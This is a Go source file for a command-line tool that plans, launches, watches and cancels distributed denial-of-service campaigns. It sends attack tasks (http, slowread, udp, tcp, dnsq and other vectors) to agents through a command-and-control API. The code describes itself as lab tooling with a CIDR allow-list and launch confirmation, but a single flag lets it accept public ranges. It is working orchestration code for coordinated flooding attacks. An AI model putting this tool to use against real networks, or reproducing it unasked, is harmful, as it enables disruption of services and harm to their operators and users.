// Command ddoscampaign plans and launches batch DDoS lab campaigns through
// the C2 REST API. It never opens attack sockets itself: launch only creates
// one attack task per selected online agent, and all targets must lie inside
// an explicit lab CIDR allow-list.
package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"text/tabwriter"
	"time"

	"atomic-lab/internal/campaign"
)

type stringList []string

func (s *stringList) String() string { return strings.Join(*s, ",") }
func (s *stringList) Set(v string) error {
	*s = append(*s, v)
	return nil
}

type csvList []string

func (c *csvList) String() string { return strings.Join(*c, ",") }
func (c *csvList) Set(v string) error {
	for _, part := range strings.Split(v, ",") {
		if p := strings.TrimSpace(part); p != "" {
			*c = append(*c, p)
		}
	}
	return nil
}

type options struct {
	command string

	apiBase     string
	token       string
	credentials string
	caFile      string
	apiTimeout  time.Duration

	name             string
	campaignID       string
	vector           string
	urls             stringList
	targets          stringList
	allowedCIDRs     csvList
	protectedIPs     csvList
	agentIDs         csvList
	agentPrefixes    csvList
	arches           csvList
	tags             stringList
	maxAgents        int
	rate             int
	concurrency      int
	durationSec      int
	maxRequests      int64
	timeoutMs        int
	priority         int
	startAt          string
	allowPublicCIDR  bool
	method           string
	payloadSize      int
	randomize        bool
	keepAlive        bool
	noCache          bool
	validateResponse bool
	responseTimeout  int
	attackOptions    string

	yes                 bool
	dryRun              bool
	output              string
	campaignsDir        string
	dispatchConcurrency int
	watch               bool
	interval            time.Duration
	watchTimeout        time.Duration
}

func bindFlags(fs *flag.FlagSet, o *options) {
	fs.StringVar(&o.apiBase, "api-base", "", "C2 API base URL (env ATOMIC_C2_API_BASE/ATOMIC_API_BASE; default from credentials file)")
	fs.StringVar(&o.token, "token", "", "C2 API bearer token (prefer env ATOMIC_C2_API_TOKEN or credentials file)")
	fs.StringVar(&o.credentials, "credentials", "lab-credentials.txt", "lab credentials file containing api.base_url and api.token")
	fs.StringVar(&o.caFile, "ca-file", "", "optional PEM CA file for the C2 API")
	fs.DurationVar(&o.apiTimeout, "api-timeout", 15*time.Second, "per-request C2 API timeout")

	fs.StringVar(&o.name, "name", "", "campaign name; record is campaigns/<name>.json")
	fs.StringVar(&o.campaignID, "campaign-id", "", "optional explicit campaign id (default name-timestamp-random)")
	fs.StringVar(&o.vector, "vector", "http", "attack vector (http, http2, h2-*, slowread, udp, tcp, dnsq, ...)")
	fs.Var(&o.urls, "url", "target URL (repeatable; URL vectors require IP-literal URLs inside allowed CIDRs)")
	fs.Var(&o.targets, "target", "target IP:port (repeatable; non-URL vectors)")
	fs.Var(&o.allowedCIDRs, "allowed-cidr", "explicit lab CIDR allow-list (required; comma-separated/repeatable)")
	fs.Var(&o.protectedIPs, "protected-ip", "optional protected IP excluded from Scope (comma-separated/repeatable)")
	fs.BoolVar(&o.allowPublicCIDR, "allow-public-cidr", false, "explicitly allow a non-lab CIDR in --allowed-cidr (default rejects public ranges)")
	fs.Var(&o.agentIDs, "agent-id", "exact online agent id (comma-separated/repeatable)")
	fs.Var(&o.agentPrefixes, "agent-prefix", "online agent id prefix (comma-separated/repeatable)")
	fs.Var(&o.arches, "arch", "agent architecture filter (comma-separated/repeatable)")
	fs.Var(&o.tags, "tag", "agent label filter: key=value or key (repeatable)")
	fs.IntVar(&o.maxAgents, "max-agents", 0, "maximum matched agents to include (0 = all, deterministic by agent id)")

	fs.IntVar(&o.rate, "rate", 0, "per-agent rate events/sec (0 -> 100)")
	fs.IntVar(&o.concurrency, "concurrency", 0, "per-agent concurrency (0 -> 16, max 256)")
	fs.IntVar(&o.durationSec, "duration-sec", 0, "per-agent attack duration seconds (0 -> 10, max 300)")
	fs.Int64Var(&o.maxRequests, "max-requests", 0, "per-agent max attempts (0 -> 100000, max 10000000)")
	fs.IntVar(&o.timeoutMs, "timeout-ms", 0, "per-agent per-operation timeout ms (0 -> 3000)")
	fs.IntVar(&o.priority, "priority", 0, "C2 task priority 0..100")
	fs.StringVar(&o.startAt, "start-at", "", "unified start time RFC3339 (e.g. 2027-01-01T12:00:00+08:00) or unix seconds")
	fs.StringVar(&o.method, "method", "", "optional attack payload method (default agent GET)")
	fs.IntVar(&o.payloadSize, "payload-size", 0, "optional attack payload_size")
	fs.BoolVar(&o.randomize, "randomize", false, "optional attack payload randomize=true")
	fs.BoolVar(&o.keepAlive, "keep-alive", false, "optional attack payload keep_alive=true")
	fs.BoolVar(&o.noCache, "no-cache", false, "optional attack payload no_cache=true")
	fs.BoolVar(&o.validateResponse, "validate-response", false, "optional attack payload validate_response=true")
	fs.IntVar(&o.responseTimeout, "response-timeout-ms", 0, "optional attack payload response_timeout_ms")
	fs.StringVar(&o.attackOptions, "attack-options", "", "JSON object of extra per-agent attack payload options (must not override core fields)")

	fs.BoolVar(&o.yes, "yes", false, "confirm launch/cancel (launch without --yes is refused)")
	fs.BoolVar(&o.dryRun, "dry-run", false, "with launch: only print the plan, never POST tasks")
	fs.StringVar(&o.output, "output", "table", "output format: table|json")
	fs.StringVar(&o.campaignsDir, "campaigns-dir", "campaigns", "directory for <name>.json campaign records")
	fs.IntVar(&o.dispatchConcurrency, "dispatch-concurrency", 1, "parallel task POSTs during launch (1..32)")
	fs.BoolVar(&o.watch, "watch", false, "status: poll until all tasks are terminal or watch-timeout")
	fs.DurationVar(&o.interval, "interval", 2*time.Second, "status --watch poll interval")
	fs.DurationVar(&o.watchTimeout, "watch-timeout", 0, "status --watch max duration (0 = until terminal or interrupted)")
}

func usage(w io.Writer) {
	fmt.Fprintln(w, `usage: ddoscampaign <command> [flags]

commands:
  agents   list/filter online agents (read-only GET /api/v1/agents)
  plan     build and print a per-agent attack plan; never POSTs tasks
  dry-run  alias of plan
  launch   require --yes; POST one attack task per planned agent and save campaigns/<name>.json
  status   GET each recorded task id and aggregate states/stats
  cancel   require --yes; POST /api/v1/tasks/{id}/cancel for each recorded task

Examples:
  ddoscampaign agents --agent-prefix agent- --arch amd64 --output table
  ddoscampaign plan --name lab-http --vector http \
    --url http://127.0.0.1:8080/ --allowed-cidr 127.0.0.0/8 \
    --agent-prefix lab- --max-agents 4 --rate 100 --concurrency 4 \
    --duration-sec 10 --max-requests 1000 --output json
  ddoscampaign launch --name lab-http --yes ...same plan flags...
  ddoscampaign status --name lab-http [--watch --interval 2s]
  ddoscampaign cancel --name lab-http --yes

API base/token: flags override environment, then api.base_url/api.token are read
from --credentials (default lab-credentials.txt). Tokens are never saved or logged.
The C2 API has no start_at field: launch waits locally until --start-at and then
POSTs tasks. Only explicit lab CIDRs are accepted unless --allow-public-cidr.`)
}

func main() {
	os.Exit(run(os.Args[1:], os.Stdout, os.Stderr))
}

func run(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		usage(stderr)
		return 2
	}
	cmd := strings.ToLower(args[0])
	switch cmd {
	case "agents", "plan", "dry-run", "launch", "status", "cancel":
	case "help", "-h", "--help":
		usage(stdout)
		return 0
	default:
		fmt.Fprintf(stderr, "ddoscampaign: unknown command %q\n", args[0])
		usage(stderr)
		return 2
	}
	o := &options{command: cmd}
	fs := flag.NewFlagSet("ddoscampaign "+cmd, flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() { usage(stderr) }
	bindFlags(fs, o)
	if err := fs.Parse(args[1:]); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}
	if fs.NArg() != 0 {
		fmt.Fprintf(stderr, "ddoscampaign: unexpected arguments: %v\n", fs.Args())
		return 2
	}
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	if err := execute(ctx, o, stdout, stderr); err != nil {
		fmt.Fprintln(stderr, "ddoscampaign:", err)
		return 1
	}
	return 0
}

func resolveAPIConfig(o *options) (string, string, error) {
	base := strings.TrimSpace(o.apiBase)
	if base == "" {
		base = strings.TrimSpace(os.Getenv("ATOMIC_C2_API_BASE"))
	}
	if base == "" {
		base = strings.TrimSpace(os.Getenv("ATOMIC_API_BASE"))
	}
	token := strings.TrimSpace(o.token)
	if token == "" {
		token = strings.TrimSpace(os.Getenv("ATOMIC_C2_API_TOKEN"))
	}
	if token == "" {
		token = strings.TrimSpace(os.Getenv("ATOMIC_API_TOKEN"))
	}
	if base == "" || token == "" {
		creds, err := campaign.LoadCredentialsFile(o.credentials)
		if err != nil {
			return "", "", fmt.Errorf("API credentials unavailable (use --api-base/--token or env, or a readable --credentials file): %w", err)
		}
		if base == "" {
			base = creds.APIBaseURL
		}
		if token == "" {
			token = creds.APIToken
		}
	}
	if base == "" || token == "" {
		return "", "", errors.New("API base URL and token are required")
	}
	return base, token, nil
}

func filterFromOptions(o *options) (campaign.AgentFilter, error) {
	tags, err := campaign.ParseTagFilters(o.tags)
	if err != nil {
		return campaign.AgentFilter{}, err
	}
	return campaign.AgentFilter{
		AgentIDs: o.agentIDs, Prefixes: o.agentPrefixes, Arches: o.arches, Tags: tags, Max: o.maxAgents,
	}, nil
}

func parseStartAt(raw string) (*time.Time, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return nil, nil
	}
	var t time.Time
	var err error
	for _, layout := range []string{time.RFC3339Nano, time.RFC3339} {
		t, err = time.Parse(layout, raw)
		if err == nil {
			u := t.UTC()
			return &u, nil
		}
	}
	if unix, serr := strconv.ParseInt(raw, 10, 64); serr == nil && unix > 0 {
		u := time.Unix(unix, 0).UTC()
		return &u, nil
	}
	return nil, fmt.Errorf("invalid --start-at %q (want RFC3339 or unix seconds)", raw)
}

func attackExtraOptions(o *options) (map[string]any, error) {
	extra := make(map[string]any)
	merge := func(k string, v any) { extra[k] = v }
	if m := strings.TrimSpace(o.method); m != "" {
		merge("method", strings.ToUpper(m))
	}
	if o.payloadSize != 0 {
		merge("payload_size", o.payloadSize)
	}
	if o.randomize {
		merge("randomize", true)
	}
	if o.keepAlive {
		merge("keep_alive", true)
	}
	if o.noCache {
		merge("no_cache", true)
	}
	if o.validateResponse {
		merge("validate_response", true)
	}
	if o.responseTimeout != 0 {
		merge("response_timeout_ms", o.responseTimeout)
	}
	if strings.TrimSpace(o.attackOptions) != "" {
		dec := json.NewDecoder(strings.NewReader(o.attackOptions))
		dec.UseNumber()
		var overlay map[string]any
		if err := dec.Decode(&overlay); err != nil {
			return nil, fmt.Errorf("invalid --attack-options JSON: %w", err)
		}
		var trailing any
		if err := dec.Decode(&trailing); err != io.EOF {
			return nil, errors.New("--attack-options must contain exactly one JSON object")
		}
		if overlay == nil {
			return nil, errors.New("--attack-options must be a JSON object")
		}
		for k, v := range overlay {
			extra[k] = v
		}
	}
	return extra, nil
}

func generateCampaignID(name string, now time.Time) (string, error) {
	b := make([]byte, 4)
	if _, err := rand.Read(b); err != nil {
		return "", fmt.Errorf("generate campaign id: %w", err)
	}
	return campaign.GenerateCampaignID(name, now, b)
}

func execute(ctx context.Context, o *options, stdout, stderr io.Writer) error {
	if o.output != "table" && o.output != "json" {
		return fmt.Errorf("invalid --output %q (want table|json)", o.output)
	}
	if o.command == "launch" && !o.yes && !o.dryRun {
		return errors.New("refusing to launch without --yes (use plan or launch --dry-run to preview)")
	}
	if o.command == "cancel" && !o.yes {
		return errors.New("refusing to cancel without --yes")
	}
	if o.apiTimeout <= 0 {
		return errors.New("--api-timeout must be positive")
	}
	if o.dispatchConcurrency < 1 || o.dispatchConcurrency > campaign.MaxDispatchConcurrent {
		return fmt.Errorf("--dispatch-concurrency outside 1..%d", campaign.MaxDispatchConcurrent)
	}
	if o.interval <= 0 {
		return errors.New("--interval must be positive")
	}
	base, token, err := resolveAPIConfig(o)
	if err != nil {
		return err
	}
	client, err := campaign.NewClient(base, token, campaign.ClientOptions{
		Timeout: o.apiTimeout, CAFile: o.caFile, AllowLoopbackSelfSigned: true,
	})
	if err != nil {
		return err
	}

	switch o.command {
	case "agents":
		return cmdAgents(ctx, client, o, stdout)
	case "plan", "dry-run":
		return cmdPlan(ctx, client, o, stdout)
	case "launch":
		return cmdLaunch(ctx, client, base, o, stdout, stderr)
	case "status":
		return cmdStatus(ctx, client, o, stdout, stderr)
	case "cancel":
		return cmdCancel(ctx, client, o, stdout, stderr)
	default:
		return fmt.Errorf("unsupported command %q", o.command)
	}
}

func filterAgents(ctx context.Context, client *campaign.Client, o *options) ([]campaign.Agent, error) {
	filter, err := filterFromOptions(o)
	if err != nil {
		return nil, err
	}
	agents, err := client.ListAgents(ctx)
	if err != nil {
		return nil, err
	}
	selected, err := campaign.SelectAgents(agents, filter)
	if err != nil {
		return nil, err
	}
	return selected, nil
}

func cmdAgents(ctx context.Context, client *campaign.Client, o *options, stdout io.Writer) error {
	selected, err := filterAgents(ctx, client, o)
	if err != nil {
		return err
	}
	if o.output == "json" {
		return writeJSON(stdout, map[string]any{"agents": selected, "count": len(selected)})
	}
	tw := tabwriter.NewWriter(stdout, 0, 4, 2, ' ', 0)
	fmt.Fprintln(tw, "AGENT_ID\tARCH\tOS\tSTATE\tONLINE\tLABELS")
	for _, a := range selected {
		labels := a.LabelMap()
		keys := make([]string, 0, len(labels))
		for k := range labels {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		parts := make([]string, 0, len(keys))
		for _, k := range keys {
			parts = append(parts, k+"="+labels[k])
		}
		fmt.Fprintf(tw, "%s\t%s\t%s\t%s\t%t\t%s\n", a.AgentID, a.Arch, a.OS, a.State, a.Online, strings.Join(parts, ","))
	}
	_ = tw.Flush()
	fmt.Fprintf(stdout, "matched_online_agents=%d\n", len(selected))
	return nil
}

func buildPlanFromAPI(ctx context.Context, client *campaign.Client, o *options) (*campaign.Plan, error) {
	if err := campaign.ValidateCampaignName(o.name); err != nil {
		return nil, err
	}
	selected, err := filterAgents(ctx, client, o)
	if err != nil {
		return nil, err
	}
	if len(selected) == 0 {
		return nil, campaign.ErrNoAgents
	}
	startAt, err := parseStartAt(o.startAt)
	if err != nil {
		return nil, err
	}
	extra, err := attackExtraOptions(o)
	if err != nil {
		return nil, err
	}
	now := time.Now().UTC()
	campaignID := strings.TrimSpace(o.campaignID)
	if campaignID == "" {
		campaignID, err = generateCampaignID(o.name, now)
		if err != nil {
			return nil, err
		}
	}
	return campaign.BuildPlan(campaign.PlanInput{
		CampaignID: campaignID, Name: o.name, Vector: o.vector,
		URLs: append([]string(nil), o.urls...), Targets: append([]string(nil), o.targets...),
		AllowedCIDRs: append([]string(nil), o.allowedCIDRs...), ProtectedIPs: append([]string(nil), o.protectedIPs...),
		Rate: o.rate, Concurrency: o.concurrency, DurationSec: o.durationSec, MaxRequests: o.maxRequests,
		TimeoutMs: o.timeoutMs, Priority: o.priority, StartAt: startAt, ExtraOptions: extra,
		AllowPublicCIDR: o.allowPublicCIDR,
	}, selected, now)
}

func cmdPlan(ctx context.Context, client *campaign.Client, o *options, stdout io.Writer) error {
	plan, err := buildPlanFromAPI(ctx, client, o)
	if err != nil {
		return err
	}
	return writePlanOutput(stdout, plan, o.output)
}

func cmdLaunch(ctx context.Context, client *campaign.Client, base string, o *options, stdout, stderr io.Writer) error {
	if err := campaign.ValidateCampaignName(o.name); err != nil {
		return err
	}
	path, err := campaign.CampaignFilePath(o.campaignsDir, o.name)
	if err != nil {
		return err
	}
	plan, err := buildPlanFromAPI(ctx, client, o)
	if err != nil {
		return err
	}
	if o.dryRun {
		return writePlanOutput(stdout, plan, o.output)
	}
	if _, statErr := os.Stat(path); statErr == nil {
		return fmt.Errorf("campaign record %s already exists; choose a new --name", path)
	} else if !errors.Is(statErr, os.ErrNotExist) {
		return fmt.Errorf("check campaign record path: %w", statErr)
	}
	if delay := campaign.StartDelay(plan.StartAt, time.Now()); delay > 0 {
		fmt.Fprintf(stderr, "campaign %s: waiting %s until %s before POSTing tasks\n", plan.CampaignID, delay.Round(time.Millisecond), plan.StartAt.Format(time.RFC3339))
		timer := time.NewTimer(delay)
		select {
		case <-ctx.Done():
			timer.Stop()
			return fmt.Errorf("interrupted before start_at: %w", ctx.Err())
		case <-timer.C:
		}
	}
	record, err := campaign.BuildRecord(plan, base, o.dispatchConcurrency, time.Now())
	if err != nil {
		return err
	}
	reqs := plan.TaskRequests()
	type dispatchResult struct {
		index int
		task  campaign.Task
		err   error
		at    time.Time
	}
	jobs := make(chan int)
	results := make(chan dispatchResult, len(reqs))
	workers := o.dispatchConcurrency
	if workers > len(reqs) {
		workers = len(reqs)
	}
	var wg sync.WaitGroup
	for w := 0; w < workers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for idx := range jobs {
				at := time.Now().UTC()
				task, err := client.CreateTask(ctx, reqs[idx])
				results <- dispatchResult{index: idx, task: task, err: err, at: at}
			}
		}()
	}
	go func() {
		for idx := range reqs {
			jobs <- idx
		}
		close(jobs)
	}()
	wg.Wait()
	close(results)
	submitFailures := 0
	for res := range results {
		node := &record.Nodes[res.index]
		at := res.at
		node.SubmittedAt = &at
		if res.err != nil {
			submitFailures++
			node.State = "submit_failed"
			node.Error = res.err.Error()
			continue
		}
		node.State = strings.ToLower(strings.TrimSpace(res.task.State))
		if node.State == "" {
			node.State = "pending"
		}
		node.CreatedAt = res.task.CreatedAt
		node.Error = res.task.Error
	}
	saveErr := campaign.SaveRecord(path, record)
	if err := writeRecordOutput(stdout, record, path, o.output); err != nil {
		return err
	}
	if saveErr != nil {
		return saveErr
	}
	if submitFailures > 0 {
		return fmt.Errorf("%d of %d task submissions failed; partial campaign saved at %s", submitFailures, len(record.Nodes), path)
	}
	return nil
}

func collectStatus(ctx context.Context, client *campaign.Client, rec *campaign.CampaignRecord, now time.Time) campaign.StatusReport {
	tasks := make(map[string]campaign.Task, len(rec.Nodes))
	fetchErrs := make(map[string]error)
	for _, node := range rec.Nodes {
		task, err := client.GetTask(ctx, node.TaskID)
		if err != nil {
			fetchErrs[node.TaskID] = err
			continue
		}
		tasks[node.TaskID] = task
	}
	return campaign.BuildStatusReport(rec, tasks, fetchErrs, now)
}

func cmdStatus(ctx context.Context, client *campaign.Client, o *options, stdout, stderr io.Writer) error {
	path, err := campaign.CampaignFilePath(o.campaignsDir, o.name)
	if err != nil {
		return err
	}
	rec, err := campaign.LoadRecord(path)
	if err != nil {
		return err
	}
	report := collectStatus(ctx, client, rec, time.Now())
	if !o.watch {
		return writeStatusOutput(stdout, &report, o.output)
	}
	start := time.Now()
	for {
		report = collectStatus(ctx, client, rec, time.Now())
		fmt.Fprintf(stderr, "campaign=%s total=%d succeeded=%d failed=%d in_progress=%d query_errors=%d\n",
			rec.CampaignID, report.Summary.Total, report.Summary.Succeeded, report.Summary.Failed,
			report.Summary.InProgress, report.Summary.QueryErrors)
		if report.Terminal() {
			break
		}
		if o.watchTimeout > 0 && time.Since(start) >= o.watchTimeout {
			break
		}
		timer := time.NewTimer(o.interval)
		select {
		case <-ctx.Done():
			timer.Stop()
			_ = writeStatusOutput(stdout, &report, o.output)
			return ctx.Err()
		case <-timer.C:
		}
	}
	return writeStatusOutput(stdout, &report, o.output)
}

type cancelResult struct {
	Index   int    `json:"index"`
	AgentID string `json:"agent_id"`
	TaskID  string `json:"task_id"`
	Action  string `json:"action"`
	State   string `json:"state,omitempty"`
	Error   string `json:"error,omitempty"`
}

type cancelReport struct {
	CampaignID string         `json:"campaign_id"`
	Name       string         `json:"name"`
	CheckedAt  time.Time      `json:"checked_at"`
	Summary    map[string]int `json:"summary"`
	Results    []cancelResult `json:"results"`
}

func cmdCancel(ctx context.Context, client *campaign.Client, o *options, stdout, stderr io.Writer) error {
	path, err := campaign.CampaignFilePath(o.campaignsDir, o.name)
	if err != nil {
		return err
	}
	rec, err := campaign.LoadRecord(path)
	if err != nil {
		return err
	}
	now := time.Now().UTC()
	report := cancelReport{CampaignID: rec.CampaignID, Name: rec.Name, CheckedAt: now, Summary: map[string]int{}}
	failed := 0
	for i := range rec.Nodes {
		node := &rec.Nodes[i]
		res := cancelResult{Index: node.Index, AgentID: node.AgentID, TaskID: node.TaskID}
		task, err := client.CancelTask(ctx, node.TaskID)
		if err != nil {
			var apiErr *campaign.APIError
			if errors.As(err, &apiErr) && apiErr.StatusCode == 409 {
				res.Action = "skipped_terminal"
				res.Error = apiErr.Message
				report.Summary["skipped_terminal"]++
			} else {
				res.Action = "failed"
				res.Error = err.Error()
				report.Summary["failed"]++
				failed++
			}
			report.Results = append(report.Results, res)
			continue
		}
		state := strings.ToLower(strings.TrimSpace(task.State))
		if state == "" {
			state = "cancelled"
		}
		res.Action = "cancelled"
		res.State = state
		report.Summary["cancelled"]++
		at := now
		node.State = state
		node.Error = task.Error
		node.CancelledAt = &at
		report.Results = append(report.Results, res)
	}
	saveErr := campaign.SaveRecord(path, rec)
	if err := writeCancelOutput(stdout, &report, o.output); err != nil {
		return err
	}
	if saveErr != nil {
		return saveErr
	}
	if failed > 0 {
		return fmt.Errorf("%d of %d cancel requests failed", failed, len(rec.Nodes))
	}
	return nil
}

func writeJSON(w io.Writer, v any) error {
	enc := json.NewEncoder(w)
	enc.SetIndent("", "  ")
	return enc.Encode(v)
}

func writePlanOutput(w io.Writer, plan *campaign.Plan, format string) error {
	if format == "json" {
		return writeJSON(w, plan)
	}
	fmt.Fprintf(w, "campaign_id=%s name=%s vector=%s nodes=%d\n", plan.CampaignID, plan.Name, plan.Vector, plan.NodeCount)
	fmt.Fprintf(w, "rate=%d concurrency=%d duration_sec=%d max_requests=%d timeout_ms=%d priority=%d\n",
		plan.Rate, plan.Concurrency, plan.DurationSec, plan.MaxRequests, plan.TimeoutMs, plan.Priority)
	fmt.Fprintf(w, "allowed_cidrs=%s protected_ips=%s\n", strings.Join(plan.AllowedCIDRs, ","), strings.Join(plan.ProtectedIPs, ","))
	start := "(none: immediate)"
	if plan.StartAt != nil {
		start = plan.StartAt.Format(time.RFC3339Nano)
	}
	fmt.Fprintf(w, "start_at=%s api_scheduling=%s\n", start, plan.APIScheduling)
	tw := tabwriter.NewWriter(w, 0, 4, 2, ' ', 0)
	fmt.Fprintln(tw, "#\tAGENT_ID\tARCH\tTASK_ID\tSTART_AT")
	for _, n := range plan.Nodes {
		ns := "-"
		if n.StartAt != nil {
			ns = n.StartAt.Format(time.RFC3339)
		}
		fmt.Fprintf(tw, "%d\t%s\t%s\t%s\t%s\n", n.Index, n.AgentID, n.Arch, n.TaskID, ns)
	}
	_ = tw.Flush()
	if len(plan.Nodes) > 0 {
		var compact bytes.Buffer
		if err := json.Compact(&compact, plan.Nodes[0].Payload); err == nil {
			fmt.Fprintf(w, "payload_per_node=%s\n", compact.String())
		}
	}
	for _, note := range plan.Notes {
		fmt.Fprintf(w, "note: %s\n", note)
	}
	return nil
}

func writeRecordOutput(w io.Writer, rec *campaign.CampaignRecord, path, format string) error {
	if format == "json" {
		return writeJSON(w, rec)
	}
	fmt.Fprintf(w, "campaign_id=%s name=%s record=%s nodes=%d\n", rec.CampaignID, rec.Name, path, len(rec.Nodes))
	start := "(none)"
	if rec.StartAt != nil {
		start = rec.StartAt.Format(time.RFC3339Nano)
	}
	fmt.Fprintf(w, "start_at=%s api_scheduling=%s dispatch_concurrency=%d\n", start, rec.APIScheduling, rec.DispatchConcurrency)
	tw := tabwriter.NewWriter(w, 0, 4, 2, ' ', 0)
	fmt.Fprintln(tw, "#\tAGENT_ID\tTASK_ID\tSTATE\tERROR")
	submitted := 0
	for _, n := range rec.Nodes {
		if n.State != "not_submitted" {
			submitted++
		}
		fmt.Fprintf(tw, "%d\t%s\t%s\t%s\t%s\n", n.Index, n.AgentID, n.TaskID, n.State, n.Error)
	}
	_ = tw.Flush()
	fmt.Fprintf(w, "submitted_or_attempted=%d\n", submitted)
	return nil
}

func writeStatusOutput(w io.Writer, report *campaign.StatusReport, format string) error {
	if format == "json" {
		return writeJSON(w, report)
	}
	s := report.Summary
	fmt.Fprintf(w, "campaign_id=%s name=%s checked_at=%s\n", report.CampaignID, report.Name, report.CheckedAt.Format(time.RFC3339))
	fmt.Fprintf(w, "total=%d succeeded=%d failed=%d in_progress=%d cancelled=%d expired=%d needs_reconcile=%d query_errors=%d unknown=%d\n",
		s.Total, s.Succeeded, s.Failed, s.InProgress, s.Cancelled, s.Expired, s.NeedsReconcile, s.QueryErrors, s.Unknown)
	fmt.Fprintf(w, "stats attempts=%d sent=%d bytes=%d errors=%d nodes_with_stats=%d\n",
		s.Stats.Attempts, s.Stats.Sent, s.Stats.Bytes, s.Stats.Errors, s.Stats.NodesWithStat)
	tw := tabwriter.NewWriter(w, 0, 4, 2, ' ', 0)
	fmt.Fprintln(tw, "#\tAGENT_ID\tTASK_ID\tSTATE\tATTEMPTS\tSENT\tBYTES\tERRORS\tERROR")
	for _, n := range report.Nodes {
		var attempts, sent, bytesN, errs int64
		if n.Stats != nil {
			attempts, sent, bytesN, errs = n.Stats.Attempts, n.Stats.Sent, n.Stats.Bytes, n.Stats.Errors
		}
		fmt.Fprintf(tw, "%d\t%s\t%s\t%s\t%d\t%d\t%d\t%d\t%s\n", n.Index, n.AgentID, n.TaskID, n.State, attempts, sent, bytesN, errs, n.Error)
	}
	_ = tw.Flush()
	if len(report.Failed) > 0 {
		fmt.Fprintf(w, "FAILED/ATTENTION nodes=%d\n", len(report.Failed))
		for _, n := range report.Failed {
			fmt.Fprintf(w, "  ! node=%d agent=%s task=%s state=%s error=%s\n", n.Index, n.AgentID, n.TaskID, n.State, n.Error)
		}
	}
	return nil
}

func writeCancelOutput(w io.Writer, report *cancelReport, format string) error {
	if format == "json" {
		return writeJSON(w, report)
	}
	fmt.Fprintf(w, "campaign_id=%s name=%s checked_at=%s\n", report.CampaignID, report.Name, report.CheckedAt.Format(time.RFC3339))
	keys := make([]string, 0, len(report.Summary))
	for k := range report.Summary {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	for _, k := range keys {
		fmt.Fprintf(w, "%s=%d ", k, report.Summary[k])
	}
	fmt.Fprintln(w)
	tw := tabwriter.NewWriter(w, 0, 4, 2, ' ', 0)
	fmt.Fprintln(tw, "#\tAGENT_ID\tTASK_ID\tACTION\tSTATE\tERROR")
	for _, r := range report.Results {
		fmt.Fprintf(tw, "%d\t%s\t%s\t%s\t%s\t%s\n", r.Index, r.AgentID, r.TaskID, r.Action, r.State, r.Error)
	}
	_ = tw.Flush()
	return nil
}
